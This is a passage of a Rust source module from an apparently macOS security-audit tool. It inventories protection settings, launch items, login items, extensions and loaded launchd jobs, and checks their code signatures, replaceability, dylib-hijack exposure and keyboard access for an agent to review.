//! This Mac's protections and the programs it starts on its own, for the agent to judge beside
//! the inventory.
//!
//! Four bundle files, under `mac/`:
//!
//! - `mac/settings.json`: System Integrity Protection, Gatekeeper, `FileVault` and the
//!   application firewall, each as the line its tool prints. An issue names one by its key.
//! - `mac/persistence.jsonl`: every launch agent and daemon outside `/System`, one per line,
//!   with the program it starts, the script an interpreter runs, and their code signatures,
//!   then what Background Task Management records that no launch folder shows ([`background`]):
//!   login items inside apps, the agents and daemons apps registered from their own bundle,
//!   and the apps that open at login, then the kernel extensions in `/Library/Extensions` and
//!   the system extensions macOS records ([`extensions`]), then Safari's extensions, then the
//!   shells' startup files, crontabs and other files that run commands ([`startup`]), then the
//!   extensions of this user's other browsers ([`browsers`]). Programs that run as root say
//!   whether this user could replace them ([`account`]). An issue names one by its path: the
//!   property list's, the app bundle's, the extension's, or the file's.
//! - `mac/dylibs.jsonl`: the programs those items run, and the apps' executables, that would
//!   load a library this user could plant ([`dylibs`]). An issue names one by its path.
//! - `mac/keyboard.jsonl`: the programs that hold a keyboard event tap now, or that TCC lets
//!   read or send key presses ([`keyboard`]). An issue names one as `{"keyboard": path}`.
//!
//! Vigil reads signatures itself because a sweep's agent runs no commands. Every tool is called
//! by its absolute path: these checks decide whether a program is trusted, and a `codesign`
//! earlier on the login shell's `PATH` could answer for it.
//!
//! An item's issue is keyed by the item's path and what it runs ([`Item::identity`]): the
//! program's and the script's paths and identities ([`Signature::identity`]), the arguments,
//! the environment, the user, and whether it runs at load or is disabled. A file's identity is
//! its signing team when Apple issued a Developer ID or App Store certificate to that team, and
//! its content otherwise. A dismissed item whose command line changes, or whose program is
//! replaced by one from someone else, is then a new issue, while an update from the same
//! developer keeps the dismissal. The identity is part of every item issue's key, so changing
//! its shape clears every item dismissal once.
//!
//! Not read yet: the other persistence locations. The records of Background Task Management
//! need Full Disk Access; without it they are a note ([`InventoryError::FullDiskAccess`]), and
//! the app asks for it ([`needs_full_disk_access`]).
//! `/System/Library/Launch*` and `/System/Library/Extensions` are left out because they are on
//! the sealed system volume.

use std::collections::BTreeMap;
use std::collections::BTreeSet;
use std::collections::HashMap;
use std::collections::hash_map::Entry;
use std::ffi::OsString;
use std::fs;
use std::io;
use std::os::unix::fs::MetadataExt as _;
use std::path::Path;
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::Mutex;
use std::sync::PoisonError;
#[cfg(test)]
use std::sync::atomic::AtomicUsize;
#[cfg(test)]
use std::sync::atomic::Ordering;

use serde::Deserialize;
use serde::Serialize;
use serde_json::json;

use crate::cancel::Cancel;
use crate::inventory::Inventory;
use crate::inventory::InventoryError;
use crate::inventory::InventorySource;
use crate::inventory::command;
use crate::inventory::command::Output;
use crate::inventory::host::account::Account;
use crate::inventory::host::background::Place;
use crate::inventory::host::browsers::BrowserExtension;
use crate::inventory::host::startup::StartupFile;
use crate::parallel;
use crate::paths;

mod account;
mod background;
mod browsers;
mod dylibs;
mod extensions;
mod keyboard;
mod launchd;
mod macho;
mod startup;

/// What the host checks found, ready for the Mac's bundle.
#[derive(Debug, Default)]
pub(crate) struct Host {
    /// Bundle files by path: `mac/settings.json` and `mac/persistence.jsonl`.
    pub(crate) files: Vec<(String, String)>,
    /// The keys of `mac/settings.json`, which an issue may name.
    pub(crate) settings: Vec<String>,
    /// Each launch item's path, which an issue may name, and the identity of what it runs,
    /// which keys that issue (see the module docs).
    pub(crate) items: BTreeMap<String, String>,
    /// Each program that can read the keyboard, by path, with the identity that keys its issue
    /// ([`keyboard::Access::identity`]).
    pub(crate) keyboard: BTreeMap<String, String>,
}

/// The settings read, by key: the tool and its arguments. Each prints one line of state.
const POSTURE: [(&str, &str, &[&str]); 4] = [
    (
        "system_integrity_protection",
        "/usr/bin/csrutil",
        &["status"],
    ),
    ("gatekeeper", "/usr/sbin/spctl", &["--status"]),
    ("filevault", "/usr/bin/fdesetup", &["status"]),
    (
        "firewall",
        "/usr/libexec/ApplicationFirewall/socketfilterfw",
        &["--getglobalstate"],
    ),
];

/// The folders launchd reads jobs from, and the one third-party kernel extensions are installed
/// in, outside the sealed system volume, under [`system_root`]. The user's own
/// `~/Library/LaunchAgents` is added at run time.
const LAUNCH_FOLDERS: [(ItemKind, &str); 3] = [
    (ItemKind::LaunchDaemon, "Library/LaunchDaemons"),
    (ItemKind::LaunchAgent, "Library/LaunchAgents"),
    (ItemKind::KernelExtension, "Library/Extensions"),
];

/// The folder [`LAUNCH_FOLDERS`] and `/Applications` are under: `/`, or in a debug build
/// `VIGIL_TEST_LAUNCH_ROOT` when set.
///
/// The CLI's end-to-end tests set it, with `HOME`, to their sandbox: each of their many sweeps
/// otherwise runs `codesign` on every launch item of the machine, which took a GitHub runner
/// over 3 s per sweep and the mutation job past its time limit (PR #69), and would find this
/// machine's apps among the components they check. Release builds ignore
/// it, so a shipped Vigil cannot be pointed away from the real folders. The real folders are
/// read by `this_macs_settings_and_items_are_read`.
pub(crate) fn system_root() -> PathBuf {
    #[cfg(debug_assertions)]
    if let Some(root) = std::env::var_os("VIGIL_TEST_LAUNCH_ROOT") {
        return PathBuf::from(root);
    }
    PathBuf::from("/")
}

/// Where launchd looks for a program named without a folder: its default `PATH`, per
/// launchd.plist(5) (`ProgramArguments`, searched with execvp(3)).
const LAUNCHD_PATH: [&str; 4] = ["/usr/bin", "/bin", "/usr/sbin", "/sbin"];

/// Programs that run a file named in their arguments, by name without a trailing version
/// (`python3.12` is `python`). For these the script is checked too, since the interpreter is
/// Apple's whatever the script does. `env` is here because it runs the rest of its arguments.
const INTERPRETERS: [&str; 15] = [
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "csh",
    "tcsh",
    "perl",
    "python",
    "python3",
    "ruby",
    "osascript",
    "node",
    "env",
    "pwsh",
];

/// Options after which an interpreter runs code given on the command line rather than a file:
/// `sh -c`, `perl -e`, `osascript -e`, `node --eval`. A short-option cluster ending in `c`
/// (`bash -lc`) counts too. The agent judges the inline code from `arguments`.
const INLINE_CODE: [&str; 4] = ["-c", "-e", "-E", "--eval"];

/// Environment variables whose values the agent sees: `DYLD_` ones make the program load other
/// code, and `PATH` can change which program a bare name finds.
fn shows_value(name: &str) -> bool {
    name.starts_with("DYLD_") || name == "PATH"
}

/// The largest property list read, in bytes. Arbitrary: launchd jobs are a few kB, and the
/// limit keeps a planted file from being read whole.
const PLIST_LIMIT: u64 = 1024 * 1024;

const CODESIGN: &str = "/usr/bin/codesign";
const SHASUM: &str = "/usr/bin/shasum";

/// Reads the settings and launch items, recording what failed in `inventory`: each setting
/// ([`InventorySource::Setting`]), launch folder ([`InventorySource::LaunchFolder`]) and launch
/// item ([`InventorySource::LaunchItem`]) on its own.
///
/// Runs `codesign` up to six times per file an item runs, and `shasum` for an unsigned one,
/// each with the inventory's time limit. A file several items run is checked once
/// ([`Checker`]), and up to [`READERS`] items are read at a time, the bundle keeping their
/// order. Once `cancel` is set it reads no more items, and
/// records the read as cancelled. The `stat` of each file has no time limit: a program on a
/// network share that does not answer blocks the sweep, as a version manager's folder there
/// does.
pub(crate) fn collect(inventory: &mut Inventory, cancel: &Cancel) -> Host {
    let settings = posture(inventory, cancel);
    let root = system_root();
    let mut folders: Vec<(ItemKind, PathBuf)> = LAUNCH_FOLDERS
        .iter()
        .map(|(kind, folder)| (*kind, root.join(folder)))
        .collect();
    let home = std::env::home_dir();
    if let Some(home) = &home {
        folders.push((ItemKind::UserLaunchAgent, home.join("Library/LaunchAgents")));
    } else {
        // Covers no item: their paths are not known without the home folder. Accepted, since
        // `home_dir` falls back to the user database, so this does not happen on a Mac.
        let folder = "~/Library/LaunchAgents";
        inventory.fail(
            InventorySource::LaunchFolder {
                path: folder.to_owned(),
            },
            InventoryError::Io {
                path: PathBuf::from(folder),
                source: io::Error::new(io::ErrorKind::NotFound, "no home folder: set HOME"),
            },
        );
    }
    let checker = Checker::new(cancel);
    let mut items = launch_items(inventory, &folders, &checker);
    items.extend(background_items(
        inventory,
        &root.join(background::FOLDER),
        &checker,
    ));
    items.extend(system_extensions(
        inventory,
        &root.join(extensions::DATABASE),
        &checker,
    ));
    items.extend(safari_extensions(inventory, &root, &checker));
    let account = match Account::current(cancel) {
        Ok(Some(account)) => Some(account),
        // `id` is part of macOS, so its absence is a failure, not a tool the user left out.
        Ok(None) => {
            let source = io::Error::new(io::ErrorKind::NotFound, "not there");
            let path = PathBuf::from("/usr/bin/id");
            inventory.fail(
                InventorySource::Account,
                InventoryError::Io { path, source },
            );
            None
        }
        Err(e) => {
            inventory.fail(InventorySource::Account, e);
            None
        }
    };
    let accounted = Accounted::of(&items, &folders, &inventory.apps);
    let loaded = loaded_jobs(
        inventory,
        &root,
        account.as_ref().map(Account::uid),
        &accounted,
        &checker,
    );
    items.extend(loaded);
    if let Some(account) = &account {
        mark_replaceable(&mut items, account);
    }
    let files = startup::collect(&root, home.as_deref(), account.as_ref());
    let browsers = home.as_ref().map_or_else(Vec::new, |home| {
        browsers::collect(inventory, &home.join("Library/Application Support"))
    });
    // Without the account, where this user could plant a library is not known: every
    // program is recorded as not read, which carries its issue.
    let programs = dylib_programs(&items, &inventory.apps);
    let hijackable = match &account {
        Some(account) if !cancel.is_cancelled() => dylibs::scan(inventory, programs, account),
        Some(_) | None => {
            dylibs::not_scanned(inventory, programs);
            Vec::new()
        }
    };
    let keyboard = if cancel.is_cancelled() {
        Vec::new()
    } else {
        keyboard::collect(inventory, &root, home.as_deref(), cancel)
    };
    Host::new(&settings, &items, &files, &browsers, &hijackable, &keyboard)
}

/// The programs the dylib check reads: what each startup item runs, then the main executable of
/// each app the inventory found.
fn dylib_programs(items: &[Item], apps: &[PathBuf]) -> Vec<dylibs::Program> {
    let item_programs = items
        .iter()
        // The kernel loads a kernel extension, not the loader, so its loads decide nothing.
        .filter(|item| !matches!(item.kind, ItemKind::KernelExtension))
        .flat_map(|item| {
            // A system extension runs as root too, but a driver (`.dext`) as `_driverkit`.
            let system_extension = matches!(item.kind, ItemKind::SystemExtension)
                && Path::new(&item.path)
                    .extension()
                    .is_none_or(|e| e != "dext");
            let as_root = item.runs_as_root() || system_extension;
            // The program, and the files an interpreter or `env` runs, of which a Mach-O tool
            // (`env /Users/me/bin/tool`) is what the loader loads. A relative path is one
            // launchd does not resolve the way Vigil could (its signature is already
            // `unreadable`), so it is not read against Vigil's own folder.
            item.program
                .iter()
                .chain(&item.scripts)
                .filter(|program| program.path.is_absolute())
                .map(move |program| dylibs::Program {
                    path: program.path.clone(),
                    used_by: item.path.clone(),
                    as_root,
                    in_app: false,
                })
        });
    let app_programs = apps.iter().filter_map(|app| match bundle_executable(app) {
        Ok(Bundled::Program(path)) => Some(dylibs::Program {
            path,
            used_by: text(app),
            as_root: false,
            in_app: true,
        }),
        // An app whose executable cannot be named runs nothing to read.
        Ok(Bundled::Codeless(_)) | Err(_) => None,
    });
    item_programs.chain(app_programs).collect()
}

/// Whether the item at `path` is one only the account lets the sweep read
/// ([`InventorySource::Account`]): this user's crontab. Daemons and the files in `/etc` are
/// read without it, so a failed `id` does not keep their issues open; it only leaves their
/// `replaceable` out for one sweep. Accepted downside: a daemon or a root-run file in `/etc` or
/// `periodic`'s folders whose only issue was being replaceable reads as resolved on that sweep,
/// which `id` failing almost never causes.
pub(crate) fn needs_account(path: &str) -> bool {
    Path::new(path).starts_with("/usr/lib/cron/tabs")
}

/// Marks each program and script that runs as root and that `account` could replace: a launch
/// daemon's, or an app's registered daemon's, that names no other `UserName`. Only those: an
/// agent runs as a user who could replace it anyway, and marking it would change the key of
/// every dismissed agent whose program is in the home folder. Extensions are not marked: the
/// kernel and `sysextd` load only root-owned copies.
fn mark_replaceable(items: &mut [Item], account: &Account) {
    for item in items {
        if !item.runs_as_root() {
            continue;
        }
        // A relative path is one launchd does not resolve the way Vigil could (its signature
        // is already `unreadable`), so it is not judged against Vigil's own folder.
        for program in item.program.iter_mut().chain(item.scripts.iter_mut()) {
            program.replaceable = program.path.is_absolute() && account.can_replace(&program.path);
        }
    }
}

/// Reads the system extensions in the database at `database`. Each is checked as a bundle: the
/// copy macOS runs when the record names one, else the bundle in the app. The database's
/// failures are of [`InventorySource::SystemExtensions`]; a check of one extension that could
/// not run is of its [`InventorySource::LaunchItem`], as in [`launch_items`].
fn system_extensions(
    inventory: &mut Inventory,
    database: &Path,
    checker: &Checker<'_>,
) -> Vec<Item> {
    let found = match extensions::read(database) {
        Ok(found) => found,
        Err(e) => {
            inventory.fail(InventorySource::SystemExtensions, e);
            return Vec::new();
        }
    };
    let read = checker.read_each(&found, |extension| {
        let bundle = extension.staged.as_ref().unwrap_or(&extension.origin);
        let mut failures = Vec::new();
        let item = bundle_item(ItemKind::SystemExtension, bundle, checker, &mut failures);
        (item, failures)
    });
    let mut items = Vec::new();
    for (extension, read) in found.into_iter().zip(read) {
        let Some((mut item, failures)) = read else {
            let what = "reading system extensions".to_owned();
            inventory.fail(
                InventorySource::SystemExtensions,
                InventoryError::Cancelled { what },
            );
            return items;
        };
        item.path = text(&extension.origin);
        item.label.clone_from(&extension.record.identifier);
        item.run_at_load = extension.runs();
        item.system_extension = Some(extension.record);
        for e in failures {
            let path = item.path.clone();
            inventory.fail(InventorySource::LaunchItem { path }, e);
        }
        items.push(item);
    }
    items
}

/// What the other sources already account for, against which [`loaded_jobs`] reads launchd.
struct Accounted {
    /// The launch folders, whose every property list [`launch_items`] reads.
    folders: Vec<PathBuf>,
    /// The bundle identifiers of the apps the inventory found, whose registered helpers
    /// Background Task Management's records hold ([`background_items`]).
    apps: BTreeSet<String>,
}

impl Accounted {
    fn of(items: &[Item], folders: &[(ItemKind, PathBuf)], apps: &[PathBuf]) -> Self {
        // An item's own path too: a folder that could not be listed still has its items' names.
        let mut folders: Vec<PathBuf> = folders.iter().map(|(_, f)| f.clone()).collect();
        folders.extend(
            items
                .iter()
                .filter_map(|item| Path::new(&item.path).parent().map(Path::to_owned)),
        );
        Self {
            folders,
            apps: apps
                .iter()
                .filter_map(|app| bundle_identifier(app))
                .collect(),
        }
    }

    /// Whether `job` is one launchd loaded from what another source reads, or one of Apple's
    /// in the sealed system volume. What is left is checked for an Apple signature after.
    fn covers(&self, job: &launchd::Job) -> bool {
        let sealed = |path: &str| path.starts_with("/System/");
        match job.submitted_by() {
            // A running app's own job, and Apple's drivers: not startup items.
            Some("runningboardd" | "kernelmanagerd") => return true,
            // A helper an app registered: Background Task Management's records hold it
            // while its app is there.
            Some("smd")
                if job
                    .parent_bundle
                    .as_ref()
                    .is_some_and(|bundle| self.apps.contains(bundle)) =>
            {
                return true;
            }
            _ => {}
        }
        if let Some(plist) = job.path.as_deref().filter(|p| p.starts_with('/')) {
            let folder = Path::new(plist).parent();
            if sealed(plist) || folder.is_some_and(|f| self.folders.iter().any(|k| k == f)) {
                return true;
            }
        }
        // The copy of a system extension macOS runs, which [`system_extensions`] lists.
        job.program
            .as_deref()
            .is_some_and(|p| sealed(p) || p.starts_with("/Library/SystemExtensions/"))
    }
}

/// The `CFBundleIdentifier` of the app at `app`, when its `Info.plist` reads.
fn bundle_identifier(app: &Path) -> Option<String> {
    #[derive(Debug, Deserialize)]
    struct Info {
        #[serde(rename = "CFBundleIdentifier")]
        identifier: Option<String>,
    }
    let bytes = paths::read_capped(&app.join("Contents/Info.plist"), PLIST_LIMIT).ok()?;
    plist::from_bytes::<Info>(&bytes).ok()?.identifier
}

/// Reads the jobs launchd has loaded (`launchctl dumpstate`, under `root`) in the system's
/// domain and those of the user `uid`, and lists each that `accounted` does not cover and that
/// does not run a program Apple signed. A `launchctl` that is not there (a test's system root)
/// lists none; one that fails is a failure of [`InventorySource::LoadedJobs`].
fn loaded_jobs(
    inventory: &mut Inventory,
    root: &Path,
    uid: Option<u32>,
    accounted: &Accounted,
    checker: &Checker<'_>,
) -> Vec<Item> {
    let tool = root.join("bin/launchctl");
    let dump = match command::run(&tool.to_string_lossy(), &["dumpstate"], checker.cancel) {
        Ok(Some(dump)) => dump,
        Ok(None) => return Vec::new(),
        Err(e) => {
            inventory.fail(InventorySource::LoadedJobs, e);
            return Vec::new();
        }
    };
    let jobs: Vec<launchd::Job> = launchd::parse(&dump, uid)
        .into_iter()
        .filter(|job| !accounted.covers(job))
        .collect();
    let read = checker.read_each(&jobs, |job| {
        let mut failures = Vec::new();
        let program = job
            .program
            .as_deref()
            .filter(|p| p.starts_with('/'))
            .map(|p| checker.check(PathBuf::from(p), &mut failures));
        (program, failures)
    });
    let mut items = Vec::new();
    for (job, read) in jobs.into_iter().zip(read) {
        let Some((program, failures)) = read else {
            let what = "reading the jobs launchd has loaded".to_owned();
            inventory.fail(
                InventorySource::LoadedJobs,
                InventoryError::Cancelled { what },
            );
            return items;
        };
        let mut item = Item::new(ItemKind::LoadedJob, job.name());
        item.program = program;
        if item
            .program
            .as_ref()
            .is_some_and(|p| p.signature == Signature::Apple)
        {
            continue;
        }
        let why = match job.path.as_deref() {
            Some(plist) if plist.starts_with('/') => {
                "loaded from a property list outside the launch folders"
            }
            _ if job.parent_bundle.is_some() => {
                "registered by an app that is not in /Applications or ~/Applications"
            }
            _ => "loaded with no property list or app that Vigil reads",
        };
        let loaded_from = job.loaded_from();
        item.label = Some(job.label.clone());
        item.arguments = job.arguments;
        item.launchd = Some(LaunchdRecord {
            domain: job.domain,
            loaded_from,
            parent_bundle: job.parent_bundle,
            why,
        });
        for e in failures {
            let path = item.path.clone();
            inventory.fail(InventorySource::LaunchItem { path }, e);
        }
        items.push(item);
    }
    items
}

/// Whether an item at `path` can come from [`loaded_jobs`]: its name, not a file's path.
pub(crate) fn may_be_loaded_job(path: &str) -> bool {
    path.starts_with(launchd::PREFIX)
}

/// The `pluginkit` extension points of Safari's extensions: web extensions, the older Safari
/// app extensions, and content blockers.
const SAFARI_POINTS: [&str; 3] = [
    "com.apple.Safari.web-extension",
    "com.apple.Safari.extension",
    "com.apple.Safari.content-blocker",
];

/// Reads Safari's extensions as `pluginkit` (under `root`) lists them for this user, each
/// checked as a bundle. A `pluginkit` that is not there (a test's system root) lists none; one
/// that fails is a failure of [`InventorySource::SafariExtensions`]. Whether Safari has each
/// one turned on is in Safari's own container, which is not read.
fn safari_extensions(inventory: &mut Inventory, root: &Path, checker: &Checker<'_>) -> Vec<Item> {
    let tool = root.join("usr/bin/pluginkit");
    let mut items: Vec<Item> = Vec::new();
    for point in SAFARI_POINTS {
        let args = ["-mAv", "-p", point];
        let listed = match command::run(&tool.to_string_lossy(), &args, checker.cancel) {
            Ok(Some(listed)) => listed,
            Ok(None) => return items,
            // One failure already covers every `.appex`; the other points would add time,
            // not coverage.
            Err(e) => {
                inventory.fail(InventorySource::SafariExtensions, e);
                return items;
            }
        };
        for (label, path) in pluginkit_lines(&listed) {
            if items.iter().any(|item| Path::new(&item.path) == path) {
                continue;
            }
            let mut failures = Vec::new();
            let mut item = bundle_item(ItemKind::SafariExtension, path, checker, &mut failures);
            item.label = Some(label.to_owned());
            // Safari runs it while Safari runs, not at login.
            item.run_at_load = false;
            for e in failures {
                let path = item.path.clone();
                inventory.fail(InventorySource::LaunchItem { path }, e);
            }
            items.push(item);
        }
    }
    items
}

/// The extensions in `pluginkit -mAv`'s output, each as its identifier and its bundle. A line
/// is a flag (`+` turned on, `-` turned off, or a space), the identifier with its version in
/// parentheses, then the UUID, the time and the path, separated by tabs. Lines without an
/// absolute `.appex` path (`(no matches)`) are skipped.
fn pluginkit_lines(listed: &str) -> impl Iterator<Item = (&str, &Path)> {
    listed.lines().filter_map(|line| {
        let mut fields = line.split('\t');
        let first = fields.next()?;
        let path = Path::new(fields.next_back()?);
        let bundle = path.is_absolute() && may_be_safari_extension(path);
        let name = first.trim_start_matches(['+', '-', '!', '=', ' ']);
        let label = name.rsplit_once('(').map_or(name, |(label, _)| label);
        bundle.then_some((label, path))
    })
}

/// Whether an item at `path` can come from [`safari_extensions`]: an app extension's bundle.
pub(crate) fn may_be_safari_extension(path: &Path) -> bool {
    path.extension() == Some("appex".as_ref())
}

/// Whether an item at `path` can come from [`system_extensions`]: a bundle named
/// `.systemextension`, or `.dext` for a DriverKit driver, as every system extension's is.
pub(crate) fn may_be_system_extension(path: &Path) -> bool {
    path.extension()
        .is_some_and(|extension| extension == "systemextension" || extension == "dext")
}

/// Whether macOS keeps this process from reading Background Task Management's records, so
/// login items are not checked until the user grants Vigil Full Disk Access.
pub fn needs_full_disk_access() -> bool {
    background::needs_full_disk_access(&system_root().join(background::FOLDER))
}

/// Whether an item at `path` can come from [`background_items`]: an app bundle or a file inside
/// one, or a record that could not be placed, whose text is never an absolute path. No launch
/// folder item is either, unless a folder on its path or its own name ends in `.app`.
pub(crate) fn may_come_from_records(path: &Path) -> bool {
    !path.is_absolute()
        || path
            .components()
            .any(|part| Path::new(part.as_os_str()).extension() == Some("app".as_ref()))
}

impl Host {
    #[expect(
        clippy::too_many_arguments,
        reason = "one argument per kind of line the host checks read, each used once"
    )]
    fn new(
        settings: &BTreeMap<&str, String>,
        items: &[Item],
        files: &[StartupFile],
        browsers: &[BrowserExtension],
        hijackable: &[dylibs::Hijackable],
        keyboard: &[keyboard::Access],
    ) -> Self {
        let settings_json =
            serde_json::to_string_pretty(settings).expect("a map of strings serializes");
        let mut lines = jsonl(items);
        lines.push_str(&jsonl(files));
        lines.push_str(&jsonl(browsers));
        Self {
            files: vec![
                ("mac/settings.json".to_owned(), settings_json),
                ("mac/persistence.jsonl".to_owned(), lines),
                ("mac/dylibs.jsonl".to_owned(), jsonl(hijackable)),
                ("mac/keyboard.jsonl".to_owned(), jsonl(keyboard)),
            ],
            settings: settings.keys().map(|key| (*key).to_owned()).collect(),
            items: items
                .iter()
                .map(|item| (item.path.clone(), item.identity()))
                .chain(
                    files
                        .iter()
                        .map(|file| (file.path.clone(), file.identity())),
                )
                .chain(
                    browsers
                        .iter()
                        .map(|extension| (extension.path.clone(), extension.identity())),
                )
                .chain(
                    hijackable
                        .iter()
                        .map(|program| (program.path.clone(), program.identity())),
                )
                .collect(),
            keyboard: keyboard
                .iter()
                .map(|program| (program.path.clone(), program.identity()))
                .collect(),
        }
    }
}

/// `rows` as JSON lines, each ending in a newline.
fn jsonl<T: Serialize>(rows: &[T]) -> String {
    rows.iter().fold(String::new(), |mut lines, row| {
        let line = serde_json::to_string(row)
            .expect("a line holds only strings, numbers, booleans, and lists and maps of them");
        lines.push_str(&line);
        lines.push('\n');
        lines
    })
}

/// The state each [`POSTURE`] tool prints, by key. A tool that cannot run is left out and
/// recorded, so the agent never reads a guess.
fn posture(inventory: &mut Inventory, cancel: &Cancel) -> BTreeMap<&'static str, String> {
    let mut settings = BTreeMap::new();
    for (key, program, args) in POSTURE {
        match command::run_any_status(program, args, cancel) {
            // Kept whatever the exit status: the printed state is the answer, and a tool that
            // reports an error prints that instead, which the agent reads as such.
            Ok(Some(output)) => {
                let text = format!("{} {}", output.stdout.trim(), output.stderr.trim());
                settings.insert(key, text.trim().to_owned());
            }
            Ok(None) => inventory.missing(program),
            Err(e) => {
                let key = key.to_owned();
                inventory.fail(InventorySource::Setting { key }, e);
            }
        }
    }
    settings
}

/// Where a launch item was found, which decides who it runs as.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
enum ItemKind {
    /// `/Library/LaunchDaemons`: runs as root unless it names a `UserName`.
    LaunchDaemon,
    /// `/Library/LaunchAgents`: runs as every user who logs in.
    LaunchAgent,
    /// `~/Library/LaunchAgents`: runs as this user.
    UserLaunchAgent,
    /// A launch agent an app registered from its own bundle (`SMAppService`), from
    /// Background Task Management's records.
    AppLaunchAgent,
    /// A launch daemon an app registered from its own bundle, which runs as root unless it
    /// names a `UserName`.
    AppLaunchDaemon,
    /// An app inside another app that starts at login (`SMLoginItemSetEnabled`).
    LoginItem,
    /// An app the user or the app added to Open at Login.
    OpenAtLogin,
    /// A kernel extension in `/Library/Extensions`, which the kernel loads once the user has
    /// allowed it in System Settings.
    KernelExtension,
    /// A system extension an app installed (`OSSystemExtensionRequest`), which runs outside the
    /// kernel (as root, or as `_driverkit` for a driver) while its `state` is
    /// `activated_enabled`.
    SystemExtension,
    /// An app extension Safari runs (a web extension, an older Safari app extension or a
    /// content blocker), as `pluginkit` lists it for this user.
    SafariExtension,
    /// A job launchd has loaded that no other source accounts for ([`loaded_jobs`]): one
    /// loaded from a property list outside the launch folders, or a helper whose app is not
    /// installed. Named `launchd:<domain>/<label>`.
    LoadedJob,
}

impl ItemKind {
    /// Whether launchd reads its `BundleProgram`, relative to the app its property list is in.
    fn in_app_bundle(self) -> bool {
        match self {
            Self::AppLaunchAgent | Self::AppLaunchDaemon => true,
            Self::LaunchDaemon
            | Self::LaunchAgent
            | Self::UserLaunchAgent
            | Self::LoginItem
            | Self::OpenAtLogin
            | Self::KernelExtension
            | Self::SystemExtension
            | Self::SafariExtension
            | Self::LoadedJob => false,
        }
    }
}

/// One launch item, login item, app that opens at login, or kernel or system extension, as the
/// agent reads it.
#[derive(Debug, Serialize)]
struct Item {
    /// The property list's path, or for a login item and an app that opens at login the app
    /// bundle's, for a kernel extension its bundle's, and for a system extension its bundle's
    /// inside the app that installed it, which an issue names. Text, with any byte that is not
    /// UTF-8 replaced, so a planted file with such a name is still listed.
    path: String,
    kind: ItemKind,
    /// Why the property list (or the bundle's `Info.plist`) could not be read, when it could
    /// not; the fields below are then empty, except `stamp` and `login_items`.
    #[serde(skip_serializing_if = "Option::is_none")]
    error: Option<String>,
    /// The size and modification time of a property list that could not be read, so that a
    /// dismissed one shows again once it changes.
    #[serde(skip_serializing_if = "Option::is_none")]
    stamp: Option<String>,
    /// The job's `Label`; for a login item and an app that opens at login, the name Background
    /// Task Management records.
    label: Option<String>,
    /// The program launchd starts: from `Program` or else the first of `ProgramArguments`, or
    /// for an agent or daemon an app registered, its `BundleProgram` inside that app. For a
    /// login item, an app that opens at login and an extension, the bundle's executable (none
    /// for a codeless kext; for a system extension, of the copy macOS runs); the bundle itself,
    /// `missing`, when it is not there.
    program: Option<Program>,
    /// `ProgramArguments`, the program's own name first. Kept whole, although an argument can
    /// hold a token: the command line is what the agent judges (`sh -c`, a download piped to a
    /// shell), and the sweep's agent cannot send anything off this Mac.
    arguments: Vec<String>,
    /// The files an interpreter in [`INTERPRETERS`] runs besides itself, in order: its first
    /// argument that is an absolute path, unless inline code comes first, and, through `env`,
    /// an interpreter given by absolute path and that interpreter's script (see [`scripts`]).
    /// A bare name `env` finds on `PATH` is not resolved or checked.
    scripts: Vec<Program>,
    /// `RunAtLoad`; `true` for a login item and an app that opens at login, which start at
    /// every login, for a kernel extension, which the kernel may load at startup or when its
    /// device appears, and for a system extension that is `activated_enabled`.
    run_at_load: bool,
    /// Whether `KeepAlive` is set: `true`, or conditions under which launchd restarts it.
    keep_alive: bool,
    /// The property list's own `Disabled` key. launchd's override database
    /// (`launchctl print-disabled`) is not read, so an item shown enabled may be turned off.
    disabled: bool,
    user_name: Option<String>,
    /// The names of the environment variables it sets, with values only where
    /// [`shows_value`] says. Other values can hold tokens, and their names are enough to judge
    /// them.
    environment: BTreeMap<String, Option<String>>,
    /// The switches System Settings > General > Login Items shows, for an item from Background
    /// Task Management's records. It runs only while both are on.
    #[serde(skip_serializing_if = "Option::is_none")]
    login_items: Option<background::Switches>,
    /// What macOS records of a system extension.
    #[serde(skip_serializing_if = "Option::is_none")]
    system_extension: Option<extensions::Record>,
    /// What launchd says of a loaded job no other source accounts for.
    #[serde(skip_serializing_if = "Option::is_none")]
    launchd: Option<LaunchdRecord>,
    /// A codeless kext's `Info.plist` as read (at most [`PLIST_LIMIT`] bytes), which keys it:
    /// the only part of it read, so a kext replaced at the same path shows again. Not in the
    /// bundle: the agent judges the path. `Debug` prints it whole.
    #[serde(skip)]
    codeless_info: Option<Vec<u8>>,
}

/// What launchd says of a loaded job, as `mac/persistence.jsonl` shows it.
#[derive(Debug, Serialize)]
struct LaunchdRecord {
    /// `system` (runs as root unless its property list names a user), `gui` or `user`.
    domain: String,
    /// The property list it was loaded from, or launchd's note in its place, `(submitted by
    /// smd)` for a helper an app registered, without smd's process id
    /// ([`launchd::Job::loaded_from`]). Not whether it is running: loaded either way, launchd
    /// starts it when asked to, and a sweep reuses its last verdict only on an unchanged bundle.
    loaded_from: Option<String>,
    /// The app that registered it, by bundle identifier.
    parent_bundle: Option<String>,
    /// Why no other source accounts for it, one line.
    why: &'static str,
}

/// A file an item runs, with its signature.
#[derive(Debug, Serialize)]
struct Program {
    path: PathBuf,
    signature: Signature,
    /// For a program that runs as root, whether this user could replace it
    /// ([`Account::can_replace`]); set by [`mark_replaceable`].
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    replaceable: bool,
}

impl Item {
    /// Whether launchd runs it as root: a daemon that names no other user.
    fn runs_as_root(&self) -> bool {
        let daemon = matches!(
            self.kind,
            ItemKind::LaunchDaemon | ItemKind::AppLaunchDaemon
        );
        daemon && self.user_name.as_deref().is_none_or(|user| user == "root")
    }

    /// An item at `path` with every field its reader fills still empty.
    fn new(kind: ItemKind, path: String) -> Self {
        Self {
            path,
            kind,
            error: None,
            stamp: None,
            label: None,
            program: None,
            arguments: Vec::new(),
            scripts: Vec::new(),
            run_at_load: false,
            keep_alive: false,
            disabled: false,
            user_name: None,
            environment: BTreeMap::new(),
            login_items: None,
            system_extension: None,
            launchd: None,
            codeless_info: None,
        }
    }

    /// An item whose property list could not be read.
    fn unread(kind: ItemKind, path: String, error: String, stamp: Option<String>) -> Self {
        Self {
            error: Some(error),
            stamp,
            ..Self::new(kind, path)
        }
    }

    /// What the item runs, as one key part (see the module docs). JSON, so no two different
    /// items can join into the same text.
    fn identity(&self) -> String {
        // Replaceable only when it is, so an item's identity, and the dismissal it keys, stays
        // as it was before replaceability was read.
